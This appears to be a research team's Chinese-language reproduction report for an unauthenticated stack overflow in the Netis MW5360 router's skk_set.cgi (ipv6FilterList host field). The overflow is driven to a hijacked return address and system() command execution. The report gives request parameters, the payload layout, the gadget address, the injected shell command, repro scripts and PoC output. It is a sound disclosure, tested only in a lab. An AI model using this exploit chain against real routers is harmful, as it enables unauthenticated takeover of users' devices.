# VULN-mw5360-76-rce-ipv6filterlist-host —— Netis MW5360 V1.0.1.7563 skk_set.cgi ipv6FilterList/host type11 sscanf 栈溢出到可控 $ra → system() 命令执行（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563（镜像 digest：
  `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞组件：`/bin/netis.cgi`（MIPS32-LE，基址 0x400000）→ `/cgi-bin/skk_set.cgi`
  → `skk_set` 0x419790 → `loop_set` 0x4193b4 → `setTblList` 0x41653c →
  `loop_setTbl` 0x41552c 的 **type 11 分支**（0x416118..0x4161e0）。顶层 MIB
  字段 `ipv6FilterList`（list）的子表 `host` 字段 type=11。
- 类型：未认证栈缓冲区溢出（CWE-121）→ 覆写已保存的 `$ra`/`$fp` 为攻击者选定的
  32 位值 → 控制流劫持 → `jal system@plt`（0x429ca0）执行攻击者命令（CWE-94）。
  这是 **VULN-mw5360-38** 的同一条溢出（type 11 `sscanf("%d,%s")` 写
  `$fp+0x40` 的 0x100 字节栈缓冲，原条目只证崩溃 7.5）；本轮把它从「只到崩溃」
  推进到「可控 `$ra`/`$fp` → 命令执行」；VULN-38 的条目和结论没有改动。它也不是
  CVE-2026-76071（同一函数内另一条 `sscanf "%d,%[^,],%[^,]"` 0x41620c，命中
  `ipFilterList` 的 `srcHost`/`destHost`，type 12，缓冲 `$fp+0x150`/`$fp+0x160`）：
  本条是 `ipv6FilterList` 的 `host`，格式串 0x427a90、缓冲 `$fp+0x40`、调用点
  0x416134。
- 触发：未认证 `POST /cgi-bin/skk_set.cgi`（无 Cookie；`skk_get.cgi?...routerState`
  返回 `"login_flag":"0"`）
  - 第一步（把命令写进共享 MIB）：`mode_name=skk_set&time_set=1&deviceName=<cmd>`
    （oid 0x158，pMib+0x1b，65 字节字符串）；`<cmd>` 形如
    `:;echo <REPRO_NONCE>>/tmp/v76_pwn;kill -9 $PPID #`（空格按 `%20` 编码送达，
    不能把空格编成 `+`，否则 cmd 里保留 `+` 而不是空格）。
  - 第二步（溢出）：`ipv6FilterList=add&rule=1&host=1,<407 字节>&proto=3&day=127&time=0:00-23:59`，
    其中 407 字节是逐字节 percent-encode 的二进制 payload。
- 溢出与劫持细节：
  - `loop_setTbl` 帧 0x1d8：`sw ra,0x1d4(sp)`、`sw fp,0x1d0(sp)`、`sw s0,0x1cc(sp)`、
    `move fp,sp`；缓冲区 `B = $fp+0x40`（0x100 字节，0x415550 处 `memset`）。
  - 0x416134 `jal sscanf`（a0=value，a1=0x427a90 `%d,%s`，a2=`$fp+0x174`，
    a3=`$fp+0x40`）把 `host` 第二段 `%s` 无宽度限制地写进 B。
  - 407 字节 `%s` 覆盖到 B+0x197（sscanf 写结尾 NUL）：
    `B+0x18c` = saved `$s0`，`B+0x190` = saved `$fp`，`B+0x194..B+0x197` =
    saved `$ra`（3 个可控字节 + 结尾 NUL）→ `$ra = 0x00410238`。
  - `sscanf` 之后 0x416148 `strchr(buf,'/')`：payload 必须在串里夹一个 `/`
    （本 PoC 放在 offset 16），否则 0x416158 在 NULL 上写 0 崩溃；0x416168
    `atoi(ptr+1)`、0x416190 `inet_pton(AF_INET6, buf, ...)`、0x4161d8 `memcpy`
    写记录后 `j 0x4164e8` 继续 loop，最终走到 epilogue 0x416520：
    `move sp,fp; lw ra,0x1d4(sp); lw fp,0x1d0(sp); lw s0,0x1cc(sp);
    addiu sp,sp,0x1d8; jr ra`（0x416534）。
  - gadget 0x410238：`addiu $t8,$fp,0xa0; move $a0,$t8; jal 0x429ca0 (system@plt)`。
    saved `$fp = DEST-0xa0` → `$a0 = DEST = 共享 MIB + 0x1b`（deviceName 字符串，
    由同一未认证 `skk_set` 预先写入）。命令串放共享 MIB 是因为 portfw_check 等栈上
    字符串在 `system()` 复用的 sp 之下会被 system 栈帧覆盖。
  - 本次抓包运行：B = 0x2b2ab5d8，DEST = 0x2b48001b（pMib = 0x2b480000），
    saved `$fp` = 0x2b47ff7b。
- 可观察现象（对照 → 触发）：
  - 对照：`ipv6FilterList=add`、`host=1,::/128` → HTTP 200 `["SUCCESS"]`，
    marker `/tmp/v76_pwn` 不存在；
  - 触发：同形 407 字节 host → CGI 被 gadget 带入 `system(cmd)`，marker 文件内容
    == `REPRO_NONCE`；随后 CGI 进程消失（`kill -9 $PPID`），boa 仍服务 `/login.html` 200。
- 证据（本目录）：
  - `evidence/VULN-mw5360-76-rce-ipv6filterlist-host.pcap` —— **106 帧**真实抓包，
    42672 字节，sha256 `469054310065b7fdfe83d20986511086af80f7c4158cd8892acb543cf2522b92`，
    本次运行 nonce `RV-351ec54b230159131f336d04`（PCAP 原始字节里出现 8 次，repro-verify 已校验）
  - `poc/vuln-mw5360-76-rce-ipv6filterlist-host.py` —— 可独立运行的 PoC，末行
    `REPRO_VERDICT: PASS ...`
  - 本报告

CVSS 3.1（按实测：未认证、网络可达，栈溢出控制 `$ra` 后调用 `system()` 执行任意命令）：
`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8（Critical）**。
说明：本 lab 的 qemu-user guest 地址布局固定（无 ASLR），pMib 与 deviceName 的
MIB offset 通过同形校准请求现场测出（§5.4）；真机是否有 ASLR / 同一地址是否可预测
未测（§7）。

## 2. 前置条件与边界

- 不需要任何会话 Cookie：`/cgi-bin/skk_set.cgi` 在出厂默认 MIB 态被
  `IGD_GetCgiHandler` 0x407900 放行（flags=1，默认 `login_flag=0`）。
- 不需要非默认配置：容器出厂 MIB 即可（默认 `ipv6FilterNum=0`）。
- `host` 值形状：`%d,%s` 要求第一段是数字（`1`），逗号后的 `%s` 串即溢出内容；
  `%s` 以空白字符终止，所以 payload 不能含空格/制表等空白字节（本次 payload 的
  0x7b 0xff 0x47 0x2b 0x38 0x02 0x41 都不是空白）。`%s` 串里必须有一个 `/`
  （0x416148 `strchr` 返回非 NULL），本 PoC 放在 offset 16，后面紧跟 'A' 填充。
- payload 字节经 form 的 percent-encoding 送达，`read_cgi_input` 能还原 0x02、
  0xFF 等任意字节（实测；`/` 编码为 %2F，`+` 编码为 %2B，避免被当作空格）。
- **保存的 `$ra` 被 sscanf 的结尾 NUL 补齐最高字节**：payload 长度必须是 0x197
  （407）；`sscanf` 写 407 字节后在 B+0x197 写 1 个 NUL，恰好是 saved `$ra`
  （B+0x194..B+0x197）的第 4 字节，于是 `$ra = 0x00410238`。写第 4 个字节会把
  串推到 0x198，越过去会破坏 B+0x198 之后的实参槽（ctx/name/table/pMib，
  `$fp+0x1d8..0x1e4`），后续 loop 与 epilogue 都要用它们。
- **命令字符串的落点不是栈**：epilogue `addiu $sp,0x1d8` 后 `$sp = B+0x198`，
  缓冲里能放命令的位置都在 `$sp` 之下；同 VULN-72/74，改用共享 MIB 的
  deviceName（pMib+0x1b），由另一条未认证 `skk_set` 先写入。deviceName 字段
  65 字节，命令需 ≤ 64 字节（本 PoC 的 cmd = `:;echo <nonce>>/tmp/v76_pwn;kill -9 $PPID #`
  共 63 字节，视 nonce 长度而定，PoC 内有长度断言）。
- 需要知道 pMib 与 deviceName 的 MIB offset：PoC 用「同形校准请求 + `docker exec`
  读 `/proc/<pid>/mem`」量出——栈上签名（saved `$fp`=0x11111111、saved `$ra`=0x416534）
  得 B；共享内存段里找 `<cmd>` 得 offset（0x1b）。qemu-user 下 pMib=0x2b480000
  固定，但 PoC 不硬编码。
- 校准与利用两条请求**等长且同头**（body 都 514 字节）。校准 payload 与利用 payload
  的 percent 编码长度相同（各 4 个非字母数字字节 → %XX）；PoC 内比对两者 body 长度。
- 校准用的自旋 CGI 被 kill 后 `/tmp/lock_all.lock` 会留下，后续任何 `skk_set.cgi`
  会直接返回 `["LOCK"]`；PoC 在发利用请求前用 `docker exec` 删除该锁（lab-only
  清理，这个锁是本次校准请求自己留下的）。
- 判定不靠 HTTP 状态码：触发请求也是 HTTP 200、body 为空；判据是容器里
  `/tmp/v76_pwn` 的内容 == `REPRO_NONCE`。
- 命令末尾带 `kill -9 $PPID`：`system()` 返回后会落进外层函数 0x410248 起的循环，
  不杀 CGI 会让它自旋；该命令让 CGI 在完成 echo 后立刻自尽，PoC 也验证了 CGI 已不在。
- 与已有条目的边界：
  - `VULN-mw5360-38`：同一 type-11 `sscanf` 溢出的崩溃版（7.5，只证 SIGSEGV）；
    本条是它的可控 `$ra` → `system()` RCE（新证据在 §5.1–§5.4）。
  - `CVE-2026-76071`：同一 `loop_setTbl` 内另一条 `sscanf`（type 12
    `%d,%[^,],%[^,]`，0x41620c，`$fp+0x150`/`$fp+0x160`）；不同字段/格式串/缓冲/调用点。
  - `CVE-2026-152159`：type 6 的 `strcpy` 分支（`lanIpAddr`）；不同分支。
  - `VULN-mw5360-72`：`loop_setTbl` 的 type 16 Base64decode 分支（`ntpTimeZone`）；
    本条是 type 11 sscanf 分支，不同输入分支与解析过程。
  - `VULN-mw5360-49/70/71/73/74/75`：其他 handler/其他分支的 RCE，互不复用同一分支。
- 边界：只在 Docker lab（qemu-mipsel-static 11.1.2）验证；未测真机；未测已登录态；
  payload 里的 IPv6 字段在 `inet_pton` 处解析失败（这是故意的，不影响 epilogue）；
  未测试 type 11 分支的其它字段。

## 3. 复现环境

- 镜像：`docker images` 自发现，tag `:1.0.1.7563`；digest
  `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
- 固件：厂商 MW5360 V1.0.1.7563，sha256
  `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`
  （rootfs 原样入镜像；`/bin/netis.cgi` 是保留 argv[0] 的 host wrapper，实际执行
  未改动的 vendor `/bin/netis.cgi.mips`，MIPS32-LE/uClibc，qemu-mipsel-static 11.1.2）
- 容器：`docker run -itdP --name mw5360_w7c3x <镜像>`（只发布 80/tcp；
  本次抓包用 `0.0.0.0:56766->80/tcp`，由 `docker port` 现查）
- 观测：`docker exec <容器> /hostbin/busybox ...`（`/proc/<pid>/mem` 读栈与共享
  MIB、`cat /tmp/v76_pwn` 读 marker）；PoC 用 `docker ps` 按端口反查容器名
- 抓包：宿主机 `lo0`，filter `tcp port 56766`；PoC 走 127.0.0.1 且禁用 HTTP 代理

## 4. 复现步骤（可重跑）

```bash
export KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 0) 全新容器
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E 'netis-mw5360:1\.0\.1\.7563$' | head -1)
docker run -itdP --name mw5360_w7c3x "$IMG"
PORT=$(docker port mw5360_w7c3x 80/tcp | sed 's/.*://')
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:$PORT/login.html   # 200

# 1) 抓包 + 严格验证（本次 pcap 就是这样抓到的）
cd /Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-76-rce-ipv6filterlist-host.py \
     --target http://127.0.0.1:$PORT --cve VULN-mw5360-76-rce-ipv6filterlist-host \
     --iface lo0 --capture-port $PORT --max-secs 60 --json
# -> PASS, nonce RV-351ec54b230159131f336d04, 106 帧

# 2) 新容器 + 同一 nonce 回写 MANIFEST
docker rm -f mw5360_w7c3x && docker run -itdP --name mw5360_w7c3x "$IMG"
PORT=$(docker port mw5360_w7c3x 80/tcp | sed 's/.*://')
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-76-rce-ipv6filterlist-host.py \
     --target http://127.0.0.1:$PORT --cve VULN-mw5360-76-rce-ipv6filterlist-host \
     --nonce RV-351ec54b230159131f336d04 --update-manifest
# -> REPRO_VERIFY: PASS

# 手工复跑 PoC：
REPRO_NONCE=RV-... python3 poc/vuln-mw5360-76-rce-ipv6filterlist-host.py --target http://127.0.0.1:$PORT
```

PoC 流程（`REPRO_VERDICT: PASS` 的前置检查）：
- 基线 `GET /login.html` 200；`skk_get routerState` login_flag=0；marker 不存在；
- 对照 `host=1,::/128` → `["SUCCESS"]` 且 marker 仍不存在；
- setup `time_set=1&deviceName=<cmd>` → `["SUCCESS"]`；
- 校准：同形 407 字节 payload（saved `$ra`=0x416534 自循环、saved `$fp`=0x11111111）
  使 CGI 自旋 → `docker exec` 读 `/proc/<pid>/mem` 找签名（MARK + saved 槽）得 B →
  读共享 MIB 映射找 `<cmd>` → DEST=pMib+0x1b；
- 利用：saved `$fp`=DEST-0xa0、saved `$ra`=0x410238 → `system(cmd)` → marker == nonce；
- 收尾：CGI 已退出、boa 仍在服务。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-76-rce-ipv6filterlist-host.pcap`
- 帧数 106，42672 字节，sha256
  `469054310065b7fdfe83d20986511086af80f7c4158cd8892acb543cf2522b92`
- 本次运行 nonce `RV-351ec54b230159131f336d04` 在 pcap 原始字节中出现 8 次
  （`repro-verify.sh` 校验 nonce 绑定通过）
- 抓包接口 `lo0`，filter `tcp port 56766`；请求里带 `X-Repro-Nonce` 头

### 5.2 PoC 输出（本次 nonce 的重跑，同等证据）

```
target=127.0.0.1 port=56766 nonce=RV-351ec54b230159131f336d04
[PASS] baseline: GET /login.html -> 200: HTTP 200
[PASS] unauthenticated context: skk_get routerState login_flag=0 (no Cookie sent): HTTP 200 login_flag=0
[PASS] lab: container publishing the port is found: mw5360_w7c3x (ok)
[PASS] baseline: marker file /tmp/v76_pwn absent before the trigger: probe='ABSENT\n'
[PASS] control: POST skk_set.cgi ipv6FilterList=add host="1,::/128" -> 200 ["SUCCESS"]: HTTP 200 body='["SUCCESS"]'
[PASS] control: benign host leaves the marker file absent: probe='ABSENT\n'
[PASS] setup: unauth skk_set.cgi time_set=1&deviceName=<cmd> -> ["SUCCESS"]: HTTP 200 body='["SUCCESS"]'
[info] body length=514 (calibration == exploit)
[PASS] calibration: spinning skk_set.cgi stack contains the signature; B measured: B=0x2b2ab5d8 pid=74
[PASS] calibration: shared-MIB SysV mapping holds deviceName <cmd> at 0x1b: DEST=0x2b48001b pMib=0x2b480000
[info] exploit body length=514 dest=0x2b48001b saved_fp=0x2b47ff7b
[PASS] exploit: controlled $ra -> gadget jal system -> marker file written: marker='RV-351ec54b230159131f336d04' expected='RV-351ec54b230159131f336d04'
[PASS] exploit: exploited skk_set.cgi process is gone (killed via $PPID): remaining=[]
[PASS] after exploit: boa still serving /login.html -> 200: HTTP 200
REPRO_VERDICT: PASS ...
```

### 5.3 静态依据（`netis.cgi.mips`，基址 0x400000）

- `skk_set` 0x419790 → `loop_set` 0x4193b4 → `setTblList` 0x41653c →
  `loop_setTbl` 0x41552c；帧 0x1d8（`sw ra,0x1d4(sp)` / `sw fp,0x1d0(sp)` /
  `sw s0,0x1cc(sp)`），缓冲 `B=$fp+0x40`（0x415550 `memset`）。
- type 11 分支：
  - 0x416118 `addiu $v0,$fp,0x174`；0x41611c `addiu $t8,$fp,0x40`
  - 0x416134 `jal sscanf`（a1=0x427a90 `%d,%s`，a2=`$fp+0x174`，a3=`$fp+0x40`）
  - 0x416148 `jal strchr(buf,'/')`；0x416158 `sb $zero,($t8)`；0x416168 `atoi(ptr+1)`；
    0x416190 `inet_pton(10, buf, ...)`；0x4161bc `addu t8, pMib, record_offset`
    （`lw v0,0x1e4($fp)`）→ 0x4161d8 `jal memcpy`；0x4161e0 `j 0x4164e8`
  - epilogue 0x416520：`move sp,fp; lw ra,0x1d4(sp); lw fp,0x1d0(sp); lw s0,0x1cc(sp);
    addiu sp,sp,0x1d8; jr ra`（0x416534）
- gadget 0x410238：`addiu $t8,$fp,0xa0` / 0x41023c `move $a0,$t8` / 0x410240
  `jal 0x429ca0`（system@plt）
- 帧几何（相对 B=$fp+0x40）：B+0x18c saved `$s0`；B+0x190 saved `$fp`；
  B+0x194 saved `$ra`；B+0x198..B+0x1a4 = `$fp+0x1d8..0x1e4` 的实参槽（ctx/name/table/pMib）。

### 5.4 地址校准的第一手观测（lab 辅助，不属抓包）

- 校准 payload（407 字节，saved `$fp`=0x11111111、saved `$ra`=0x416534，前缀
  `MARKERMARKERMARK/` 无空格字符）发出后，容器内出现自旋的
  `/qemu-mipsel-static -0 ./skk_set.cgi` 进程；PoC 从 `/proc/<pid>/mem` 的 8 MiB
  栈映射里找到签名 `0x11111111 0x34 0x65 0x41 0x00`，B=0x2b2ab5d8；在 rw-s SYSV
  共享映射（0x2b480000..0x2b48b000）里找到 `<cmd>` 位于 offset 0x1b；
  随后 kill 该自旋进程、删 `/tmp/lock_all.lock`，再发利用请求。
- 利用 payload 与校准 payload 仅 7 个字节不同（offset 0x190..0x196），
  长度与编码后 body 长度均为 514 字节。

## 6. 对照与判定标准

| 变量 | 对照 | 触发 |
|---|---|---|
| `host` 值 | `1,::/128` | `1,` + 407 字节 payload |
| HTTP 响应 | 200 `["SUCCESS"]` | 200 空 body（CGI 被 system 命令 kill） |
| `/tmp/v76_pwn` | 不存在 | 内容 == REPRO_NONCE |
| CGI 进程 | 正常结束 | 消失（`kill -9 $PPID`） |
| boa | 200 | 仍 200 |

- 判 PASS 的充分条件：marker 内容 == `REPRO_NONCE`（不是 HTTP 200），
  且 `repro-verify.sh` 的 strict 校验在 PCAP 里找到本次 nonce。

## 7. 没测 / 未成功的部分（如实边界）

- 只在 Docker lab（qemu-mipsel-static 11.1.2，无 ASLR 的固定 guest 地址）验证；
  真机上 ASLR/内存布局是否可预测未测，若不可预测 AC 应另评。
- 未测已登录态；未测真实设备。
- 利用 payload 的 IPv6 部分在 `inet_pton` 解析失败（故意），不影响走完到
  epilogue；没有测试 `inet_pton` 成功路径；未测 type 11 分支的其它字段。
- 校准靠 `docker exec` 读 `/proc/<pid>/mem`/共享映射，属 lab 观测手段，
  真实攻击者需另行预测地址。
- 未对其他硬件版本/固件版本验证。

## 8. 参考

- `REPORT-VULN-mw5360-38-stkof-ipv6filterlist-host.md`（同一 type-11 溢出的崩溃版）
- `REPORT-VULN-mw5360-72-rce-loopsettbl-ntptimezone.md`（同一函数 type 16 分支的
  RCE 与共享 MIB 命令串技法）
- `REPORT-VULN-mw5360-74-rce-br-host-vendor.md`（同技法：deviceName 作命令字符串）
- `REPORT-VULN-mw5360-49-rce-login-stkof-system.md`（gadget 0x410238 的来源）
- `REPORT-CVE-2026-76071.md`（同函数 type 12 sscanf，不同字段/缓冲）
- `REPORT-CVE-2026-152159.md`（type 6 strcpy 分支）
